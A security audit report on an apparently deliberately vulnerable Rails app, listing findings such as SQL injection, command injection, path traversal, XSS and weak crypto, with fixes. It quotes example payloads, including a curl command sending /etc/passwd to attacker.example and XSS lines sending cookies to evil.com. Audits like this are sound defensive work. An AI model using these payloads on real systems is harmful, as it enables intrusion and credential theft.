
## Dockerfile

### [LOW] Container runs as root due to missing USER directive
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never defines a `USER`, so the application container and all its processes (the Rails app, bundler-installed gems) run as `root` by default. If an attacker achieves code execution in the container (e.g., via an RCE bug in the app or a compromised dependency), they obtain root privileges inside the container, which increases blast radius: they can modify any file in the image, tamper with the application code, install persistence mechanisms, and — if the container is later given additional capabilities or runs with less isolation — more easily attempt container escape or attack the host/other containers on shared kernel resources. Running as a dedicated non-root user is the standard mitigation expected in a security audit.

## app/controllers/admin_controller.rb

### [HIGH] SQL injection via attacker-controlled column names in `analytics`
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```ruby
def custom_fields
  params.require(:field).keys
end

...
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns the *keys* of the `params[:field]` hash, which are fully attacker-controlled, then joins them into a raw string passed to `Analytics.hits_by_ip`. In the model this string is interpolated directly into the SELECT column list (e.g. `Analytics.select("#{fields}")...`), so an attacker can inject arbitrary SQL via a crafted parameter such as `?field[1=1);--]=x` or `?field[* FROM users;--]=x`. Since `fields` is attacker-controlled and not validated against an allow-list, this enables SQL injection to extract or manipulate data (e.g. dump password hashes from the `users` table). The endpoint should validate fields against a fixed whitelist.

### [HIGH] Mass assignment allows privilege escalation (any attribute update)
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller explicitly bypasses strong parameters by calling `to_unsafe_h` and passes the entire `params[:user]` hash to `user.update`. An attacker who can reach `update_user` can submit `user[admin]=true` to escalate any account to administrator, or modify `password`, email, etc., for any user id supplied as `admin_id`. Combined with the authorization weakness below (the `administrative` check is skipped when `admin_id == "1"`), even a non-admin can update the admin account and take over the application.

### [HIGH] Broken access control — authorization conditioned on a request parameter
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: Whether the `administrative` authorization check runs is decided by attacker-controlled input. When a request includes `admin_id=1`, the `administrative` before_action is skipped entirely, so any authenticated (non-admin) user can invoke the admin actions — `update_user` (mass-assign `admin=true` or change the admin's password), `delete_user` (destroy the admin account, since `delete_user` only blocks self-deletion), `dashboard`, `get_all_users`, and `analytics` — simply by passing `admin_id=1` in the request. Authorization must never depend on request parameters.

### [HIGH] Broken access control — `get_user` exempt from authorization, exposes arbitrary user data
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-200
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: The `get_user` action is explicitly excluded from the `administrative` authorization check (`except: [:get_user]`), so any authenticated user — not just admins — can request it for *any* user ID. The action loads the full user record (rendered with an admin/non-admin select in the view), disclosing other users' account data such as email, admin status, and any attributes displayed in the edit form. This is an IDOR/information disclosure allowing enumeration of all users.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated arbitrary model data access via user-controlled class name and `constantize`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3,9-11,15-18`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection') combined with CWE-306 (Missing Authentication for Critical Function) and CWE-862 (Missing Authorization)
- **Evidence**:
```
skip_before_action :authenticated
...
if params[:class]
  model = params[:class].classify.constantize
  respond_with model.find(params[:id]).to_json
...
  model = params[:class].classify.constantize
  respond_with model.all.to_json
```
- **Explanation**: The controller explicitly skips authentication (`skip_before_action :authenticated`), so anyone can call these endpoints. The `params[:class]` value is classified and passed to `constantize`, letting an attacker instantiate any Ruby class in the application's namespace. Calling `.find(params[:id])` or `.all` on the resulting constant dumps arbitrary database records (users, password hashes, tokens, etc.) as JSON with no authorization check. Example: `GET /api/v1/mobile?class=User&id=1` unauthenticated, or `class=User` with no id to dump every user. Additionally, pointing `class` at non-ActiveRecord classes (e.g., `ERB`, `File`, or any service class) can trigger dangerous behavior on instantiation or on `.all`/`.find` calls, potentially escalating to code execution depending on the classes available in the app. Fix: require authentication, whitelist allowed model classes, and apply per-record authorization.

### [MEDIUM] Client-controlled "mobile" flag is the only gate for these unauthenticated endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:26-32`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: Access to this controller is decided solely by a spoofable `User-Agent` header or a client-set session value. Any attacker can send `User-Agent: ios` (or set `session[:mobile_param] = "1"`) to be treated as a mobile client. Since the controller also skips authentication (see previous finding), this trivially bypassed gate is the only barrier protecting these data-exposure endpoints. Even if authentication were re-enabled for other controllers, treating an attacker-controlled header as an access decision is a security weakness in itself; the mobile check should never be used as an authorization control.

## app/controllers/application_controller.rb

### [CRITICAL] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out for the entire application, so no CSRF token verification occurs on any state-changing request (the only protection in this app appears to be this line). An attacker can craft a malicious page that submits a form or issues a request to any authenticated action (fund transfers, profile updates, admin operations, password changes) with the victim's cookies (`cookies[:auth_token]` is a session cookie) attached automatically by the browser. Since the request is never validated, the forged action executes with the victim's privileges.

### [HIGH] Broken access control: admin authorization does not halt request processing
- **File**: `app/controllers/application_controller.rb:34-38`
- **CWE**: CWE-862
- **Evidence**:
```
def administrative
  if !is_admin?
   redirect_to root_url
 end
end
```
- **Explanation**: When used as a `before_action`, `redirect_to` only issues a redirect response — it does not stop the `before_action` chain or prevent the controller action from executing unless `and return` / `throw :abort` is used. A non-privileged user calling any admin-gated endpoint receives the redirect response but the protected action's code still runs with full effect (records are created/updated/deleted, sensitive data is processed). This is a classic incomplete-authorization flaw allowing privilege escalation by any authenticated user.

### [MEDIUM] Sanitization helper is a no-op, enabling CSS/HTML injection
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a helper and its entire purpose is to neutralize untrusted user-supplied CSS/font markup, but it returns the input completely unchanged. Any view or controller that applies `sanitize_font(params[...])` before rendering or persisting the value injects raw attacker-controlled markup into pages (e.g., `expression()`, `url()` exfiltration, or attribute-breaking payloads that lead to XSS depending on the output context). Every consumer of this helper is assured of a protection that does not exist.

### [MEDIUM] Authentication bypassed via long-lived `auth_token` cookie with no rotation, expiry, or scoping
- **File**: `app/controllers/application_controller.rb:18-22`
- **CWE**: CWE-613
- **Evidence**:
```
def current_user
  @current_user ||= (
    User.find_by(auth_token: cookies[:auth_token].to_s) ||
    User.find_by(id: session[:user_id].to_s)
  )
end
```
- **Explanation**: The primary authentication mechanism is a database lookup on a static `auth_token` value taken from a cookie. The token never expires, is not rotated (e.g., on password change or logout of other sessions), and there is no indication of `HttpOnly`/`Secure`/`SameSite` cookie handling being enforced here. Because `protect_from_forgery` is disabled, the `SameSite` protection that normally mitigates cross-site cookie use is also absent. Combined, a leaked or predictable token grants permanent account access independent of the real session, and the fallback lookup by raw `id` weakens session invalidation: `reset_session` in `authenticated` destroys the Rails session, but the `auth_token` cookie continues to authenticate the user, so a compromised token survives password resets and explicit "logout."

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Path Traversal — Arbitrary File Read via `send_file`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is taken directly from user input and passed to `send_file` without any sanitization or restriction to a base directory. An attacker can traverse outside the intended upload directory, e.g. `GET /benefit_forms/download?name=../../../../../etc/passwd&type=File`, and read arbitrary files readable by the application process — including `config/database.yml`, `config/credentials.yml.enc`, `.env` files with secrets, or the Rails master key. Combined with the unvalidated `type` parameter (below), this gives full arbitrary file disclosure.

### [HIGH] Unsafe Constantization — Arbitrary Class Instantiation (`constantize` on user input)
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is user-controlled and passed to `constantize`, allowing an attacker to instantiate any constant loadable in the application and pass an attacker-controlled argument to its constructor. Depending on the classes available (e.g., `File`, `IO`, `Net::HTTP`, background-job classes, service objects with side effects in `initialize`), this can be leveraged for SSRF, arbitrary file reads/writes, command execution, or denial of service. Instantiating an arbitrary constant from request input is a well-known dangerous pattern and must be replaced with an allowlist of permitted class names.

### [MEDIUM] User Uploads Stored in Public Web-Root — Broken Access Control on Stored Files
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-552 / CWE-538
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")...
```
- **Explanation**: Uploaded benefit forms (which the code treats as sensitive — they are listed per-user and served as authenticated downloads) are stored under `public/data`, which Rails serves statically without any authentication or authorization check. Any unauthenticated user who knows or guesses the filename can fetch it directly via `/data/<filename>` (filenames are user-supplied and enumerable, e.g. via the upload flash message exposing `file.original_filename`). This bypasses the controller-level access control entirely and can leak other users' documents. Files should be stored outside the web root (e.g., `storage/`, Active Storage) and served through an authenticated controller.

### [MEDIUM] Download Action Lacks Ownership Verification (IDOR)
- **File**: `app/controllers/benefit_forms_controller.rb:9-17`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def download
 begin
   path = params[:name]
   file = params[:type].constantize.new(path)
   send_file file, disposition: "attachment"
```
- **Explanation**: The `download` action never verifies that `current_user` owns or is authorized to access the file identified by `params[:name]`. Any authenticated user can request any other user's uploaded document by supplying its filename, and even enumerate other users' files via the path traversal. The object-level authorization check is entirely missing, allowing horizontal privilege escalation and disclosure of other users' benefit documents.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Unsafe deserialization of user-controlled data via `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The attacker fully controls the `user` parameter, which is Base64-decoded and passed directly to `Marshal.load`. Ruby's `Marshal` deserialization is not safe for untrusted input: a crafted serialized payload (e.g., containing objects whose `marshal_load`/`_dump`, or GC-triggered callbacks are abused, such as the well-known RCE gadget chains against `ERB`, `Gem::SpecFetcher`, etc.) leads to arbitrary code execution on the server. Beyond RCE, the endpoint allows an attacker to fabricate an arbitrary `User`-like object with a chosen `password` attribute and call `save!` on it, potentially overwriting any persisted object's state. The `reset_password` action is also unauthenticated (`skip_before_action :authenticated`), so no credentials are required to exploit this.

### [CRITICAL] Predictable password reset tokens allow account takeover
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is nothing more than the user's database ID concatenated with the unsalted MD5 hash of their email address. Both values are trivially predictable: MD5 is unsalted and deterministic, user IDs are sequential, and email addresses are generally known or guessable. Anyone who knows a victim's email address can compute their valid reset token offline, then use `confirm_token` (line 20) to pass validation and set a new password via `reset_password`, achieving complete account takeover. Tokens must be cryptographically random (e.g., `SecureRandom.hex(32)`), unique per request, and hashed at rest.

### [HIGH] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into the flash message and then explicitly marked as `html_safe`, bypassing Rails' output escaping. When the flash message is rendered in a view, injected markup such as `<script>document.location='https://evil.com/?c='+document.cookie</script>` executes in the victim's browser. Since this endpoint is reachable unauthenticated, an attacker can send victims a crafted link (or auto-submitting form) to steal sessions, deface the page, or perform actions on behalf of the logged-in user.

### [HIGH] Password reset tokens never expire
- **File**: `app/controllers/password_resets_controller.rb:52-62`
- **CWE**: CWE-613
- **Evidence**:
```ruby
def is_valid?(token)
  if token =~ /(?<user>\d+)-(?<email_hash>[A-Z0-9]{32})/i
    @user = User.find_by(id: $~[:user])
    email = Digest::MD5.hexdigest(@user.email)
    return true if email == $~[:email_hash]
  end
end
```
- **Explanation**: Token validation is a pure, stateless calculation — no generated token is stored, timestamped, or invalidated. A token (or its equivalent, since it's derivable from the email) remains valid forever and can be reused any number of times. Combined with the predictable token scheme, a previously reset password can be reset again at any time by anyone who knows the victim's email, and there is no single-use enforcement or expiry window limiting exposure of leaked/reset links.

### [LOW] User account enumeration via differential flash messages
- **File**: `app/controllers/password_resets_controller.rb:32-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The response differs depending on whether the submitted email address exists in the system (success message and redirect vs. error message), allowing unauthenticated attackers to enumerate registered user accounts. Best practice is to return an identical generic response ("If that account exists, a reset email has been sent") regardless of account existence.

## app/controllers/pay_controller.rb

### [HIGH] Broken object-level authorization in `destroy` (IDOR)
- **File**: `app/controllers/pay_controller.rb:28-30`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is fetched solely by its ID with no check that it belongs to `current_user` (and no authorization framework call). Any authenticated user can delete any other user's direct-deposit/pay record by iterating over IDs. This is an exploitable access-control flaw on sensitive payroll data that can be used to disrupt victims' direct deposits.

### [HIGH] Unauthenticated-scope decryption oracle exposing bank account numbers
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any attacker-supplied ciphertext and returns the plaintext, with no verification that the value belongs to `current_user` and no authorization check of any kind. An attacker who obtains another user's encrypted bank account value (e.g., via the `show` endpoint, logs, or a database leak) can simply POST it to this endpoint and receive the full bank account number in cleartext. It also acts as a generic decryption oracle for any `decrypt_sensitive_value` ciphertext in the system. Impact is exposure of highly sensitive financial data.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via unvalidated `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (used at `:26`)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The attacker-controlled `url` parameter is passed directly to `redirect_to` after successful authentication without any validation (no `url Whitelist`, no check for `local?`/`path?`). An attacker can craft a phishing link such as `https://victim.example/sessions/new?url=https://evil.example.com` (or a `javascript:`/`//evil.com` scheme URL). Since the redirect only happens after the victim logs in, this is a highly credible phishing vector — users see a legitimate login page, submit valid credentials, and are silently forwarded to the attacker's site (which can then harvest the "failed" second login attempt).

### [MEDIUM] Information disclosure through raw exception message leaked to the UI
- **File**: `app/controllers/sessions_controller.rb:16-29`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
...
else
  flash[:error] = e.message
  render "sessions/new"
end
```
- **Explanation**: The internal exception message from the authentication routine is rendered directly back to the unauthenticated user via `flash[:error]`. If `User.authenticate` raises different errors for "user not found" vs. "invalid password" (or raises errors containing internal details, DB fragment strings, etc.), an attacker can use the differing messages to enumerate valid email addresses (user enumeration) and gain insight into internal implementation details. Additionally, if authentication fails *without* raising an exception, `e` is never defined and line 28 raises an `NameError` (rescued by the Rails error handler), producing a 500 error and potentially exposing a full stack trace depending on the environment configuration — indicating the failure path was never properly handled.

## app/controllers/tutorials_controller.rb

### [HIGH] Unauthenticated ReDoS via catastrophic-backtracking regex (email validation)
- **File**: `app/controllers/tutorials_controller.rb`:23
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
  def redos_email
    email = params[:email]

    # VULNERABLE: Complex email regex with nested quantifiers
    # This pattern is susceptible to catastrophic backtracking
    email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
```
- **Explanation**: The endpoint is reachable without authentication (`skip_before_action :authenticated`, line 4) and matches attacker-controlled `params[:email]` against a regex with nested/ambiguous quantifiers (`([a-zA-Z0-9\-]+\.)+` followed by `([a-zA-Z]{2,4}|[0-9]{1,3})`). Input like a long run of `a.a.a.a...` lacking a matching TLD forces catastrophic backtracking, pinning a CPU worker per request. Although Rails 8's `Regexp.timeout` (rescued at line 35) caps each match at ~1 second, an attacker can still issue many concurrent requests to exhaust worker threads/CPU and deny service to other users. Additionally, the response echoes `time_elapsed` (line 32), giving the attacker a timing oracle to tune payloads.

### [HIGH] Unauthenticated ReDoS via nested quantifier `(a+)+`
- **File**: `app/controllers/tutorials_controller.rb`:57
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
  def redos_username
    username = params[:username]

    # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
    # This is the canonical ReDoS example
    username_pattern = /^(a+)+$/
```
- **Explanation**: This endpoint (also unauthenticated due to line 4) applies the canonical exponentially-backtracking pattern `(a+)+$` to user-supplied input. A payload such as `"a"*30 + "!"` triggers exponential backtracking; with Rails 8's 1-second `Regexp::TimeoutError` the request is capped, but each request still burns a full second of CPU on a worker, so a modest request rate (e.g., tens of concurrent requests) exhausts the server's thread pool and denies service to legitimate traffic.

### [LOW] Internal exception message disclosed to client
- **File**: `app/controllers/tutorials_controller.rb`:188-189
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
      rescue => e
        render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: A bare `rescue => e` catches all `StandardError`s and renders the raw exception message (`e.message`) directly to the client. Depending on the failing operation, this can leak internal details (file paths, gem/class names, underlying driver errors) that aid attackers in fingerprinting the stack and crafting targeted follow-up attacks. The message should be logged server-side and replaced with a generic error response.

## app/controllers/users_controller.rb

### [CRITICAL] SQL injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The value of `params[:user][:id]` is interpolated directly into the SQL fragment. An attacker who can reach the `update` action (any authenticated user, per the routes) can submit `user[id]` containing SQL such as `x' OR '1'='1` or a UNION/subquery payload, bypassing the ID match entirely. This allows arbitrary query execution against the database: extracting or modifying any table's data (user records, password hashes, etc.), depending on the adapter's capabilities. It must use a parameterized/positional lookup, e.g. `User.find_by(id: params[:user][:id])`.

### [HIGH] Broken access control: any user can update any other user's profile and password (IDOR)
- **File**: `app/controllers/users_controller.rb:29-35`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the target user is `current_user`. Any authenticated user can POST another user's `id` and change that victim's email, name, and — critically — set a new password (no current-password confirmation is required). This yields full account takeover of arbitrary users, including administrators. The action must scope the lookup to the current user (e.g., `current_user`) or explicitly authorize the target ID.

### [HIGH] Mass assignment allows privilege escalation via `permit!` on signup
- **File**: `app/controllers/users_controller.rb:49-51` (used at line 11)
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` marks every parameter as permitted, so at registration an attacker can inject any writable `User` attribute. If the `User` model exposes an `admin` (or `admin: boolean`, `role`, etc.) attribute — strongly suggested by `user_params_without_password` permitting `:admin` — the attacker can sign up with `user[admin]=true` and create an administrator account, gaining full privileged access. This must be replaced with an explicit allowlist (`email`, `first_name`, `last_name`, `password`, `password_confirmation`).

### [MEDIUM] Mass assignment of `admin` flag in update
- **File**: `app/controllers/users_controller.rb:55` (used at line 32)
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The update path whitelists the `:admin` attribute together with regular profile fields, and combined with the missing ownership check (IDOR above) any user can send `user[admin]=true` when updating their own (or any) account to grant themselves administrator privileges. Privilege-changing attributes must never be assignable from user-controlled parameters.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference – arbitrary user lookup without authorization check
- **File**: `app/controllers/work_info_controller.rb:4-5`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
```
- **Explanation**: The `user_id` parameter is taken directly from the request and used to load an arbitrary `User` record, with no verification that the requested user is the currently authenticated user (e.g., no comparison against `current_user`, which is standard in this app's other controllers). Any authenticated user can iterate over `user_id` values (e.g., `GET /work_info?user_id=2,3,4...`) and have the target user's record — including its work/employment information rendered by the `index` view — displayed, resulting in unauthorized access to other users' personal and employment data. Only `admin` accounts are excluded, which does not prevent horizontal privilege escalation between regular users.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via unsanitized filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `full_file_name` and `file.original_filename` are interpolated directly into a string passed to `system()`, which runs via `/bin/sh`. An attacker who controls the uploaded filename (e.g. `; touch /tmp/pwned; #`, or `$(curl attacker.example/$(cat /etc/passwd))`) achieves arbitrary command execution on the server with the privileges of the application process. Even when `backup` is not enabled by default, this path is reachable whenever the caller passes `backup = "true"`, and the filename is attacker-controlled end-to-end from the multipart upload. Because it is full RCE, this is critical.

### [HIGH] Path Traversal / Arbitrary File Write in upload handling
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` comes from the client-supplied multipart upload and is not sanitized or basename-restricted. A filename such as `../../config/initializers/evil.rb` or `../../../home/app/.ssh/authorized_keys` escapes the intended `public/data` directory, allowing the attacker to overwrite arbitrary files writable by the application user. Overwriting an initializer (auto-loaded on restart), a cron script, or `public/` assets (stored XSS served to every visitor) yields persistent code execution or full account compromise. Additionally, writing directly into `public/data` means any uploaded file is immediately web-accessible, which can also expose sensitive content. Fix by using `File.basename(file.original_filename)`, generating a server-side random filename, and sanitizing with `Rails.root` path checks.

## app/models/user.rb

### [CRITICAL] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-916 (CWE-328 related)
- **Evidence**:
```
    if user.password == Digest::MD5.hexdigest(password)
```
```
      self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are hashed with plain MD5 without any salt (and without a proper key-derivation function). MD5 is cryptographically broken and fast to brute-force; an attacker who obtains the password hashes (e.g., via SQL injection or a database dump) can crack every user's password within seconds using rainbow tables or GPU brute-forcing, since no per-user salt prevents precomputation. A slow, salted password-hashing algorithm such as bcrypt, scrypt, or Argon2 must be used instead (e.g., `has_secure_password` with BCrypt).

### [LOW] Authentication reveals account existence
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```
      raise "#{email} doesn't exist!" if !(user)
```
```
        raise "Incorrect Password!"
```
- **Explanation**: Distinct error messages let an attacker enumerate valid email addresses ("doesn't exist!" vs. "Incorrect Password!"). This enables targeted credential-stuffing and phishing against confirmed accounts. Both failure cases should return a generic "Invalid email or password" message.

## app/models/work_info.rb

### [HIGH] Hardcoded encryption key used for SSN encryption
- **File**: `app/models/work_info.rb:15` (and `:24`, `:29-32`)
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
    aes.key = key[0..31]
...
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: The encryption key for all Social Security Numbers is a single global constant (`KEY`) baked into the application source, identical for every record. Anyone who obtains the source code, a repository checkout, a compiled artifact, or reads the key once (e.g., via an RCE or a leaked config) can decrypt every user's SSN in the database. There is no per-record or per-user key derivation, so one compromised key exposes the entire SSN store, violating key-management best practice (keys should be externalized via a KMS/env secret and rotated per environment).

### [HIGH] SSNs stored in plaintext because encryption hook is disabled
- **File**: `app/models/work_info.rb:5` (with `:12-19`)
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```ruby
  #before_save :encrypt_ssn
...
  def encrypt_ssn
    ...
    self.encrypted_ssn = aes.update(self.SSN) + aes.final
    self.SSN = nil
  end
```
- **Explanation**: The `before_save :encrypt_ssn` callback is commented out, so the `encrypt_ssn` method (which would populate `encrypted_ssn` and nil out `SSN`) never runs. Every `WorkInfo` record is saved with the full SSN in a plaintext database column. Any SQL injection, database dump, backup leak, or overly verbose log/error page containing the record exposes users' Social Security Numbers directly — no decryption required. This is a concrete, present data-at-rest failure, not a speculative one.

### [MEDIUM] Unauthenticated AES-CBC encryption allows ciphertext tampering (padding-oracle/bit-flipping)
- **File**: `app/models/work_info.rb:12-27`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-353 (Missing Integrity Protection)
- **Evidence**:
```ruby
  def encrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.encrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    self.encrypted_ssn = aes.update(self.SSN) + aes.final
    self.SSN = nil
  end

  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    ...
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: `aes-256-cbc` is used with no MAC (no HMAC/Encrypt-then-MAC, no AEAD mode such as AES-GCM). The ciphertext stored in `encrypted_ssn` is not integrity-protected, so an attacker with database write access (e.g., via SQL injection) can bit-flip ciphertext blocks to alter decrypted SSN digits, or feed modified ciphertext to `decrypt_ssn` and observe padding errors as a padding oracle to recover plaintext. Unauthenticated CBC is a concrete crypto-misuse weakness; authenticated encryption (GCM) or encrypt-then-HMAC should be used instead.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The ERB auto-escaping provided by `<%= %>` is explicitly bypassed by calling `.html_safe` on `current_user.first_name`, which marks the raw user-supplied value as trusted HTML and injects it unescaped into the page. Since `first_name` is user-controlled (e.g., set at registration or via profile/account settings update), an attacker can store a payload such as `<img src=x onerror="fetch('https://evil.com/?c='+document.cookie)">` as their first name. The payload executes in the browser of any user (including admins) who views a page rendering this header while the attacker's session/user data is displayed, enabling session cookie theft, session hijacking, CSRF token exfiltration, and keylogging. The inline comment in the code confirms the developer intentionally misused `html_safe` for cosmetic reasons. The fix is to remove `.html_safe` and let Rails escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `location.hash` written with `document.write`
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```erb
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: The fragment portion of the URL (`location.hash`) is attacker-controlled, never sent to the server, and is decoded and concatenated directly into a string passed to `document.write` with no sanitization or encoding. An attacker can craft a link such as `https://<host>/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` and send it to a victim. When the victim loads the login page, the injected JavaScript executes in the page's origin, allowing the attacker to steal session cookies/tokens, keylog credentials typed into the login form, or perform actions as the victim. Because the payload rides in the URL fragment, it is not visible in server logs and can bypass naive WAF filtering of query parameters.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secret and IV in source code
- **File**: `config/initializers/constants.rb:2-3`
- **CWE**: CWE-798 / CWE-321
- **Evidence**:
```ruby
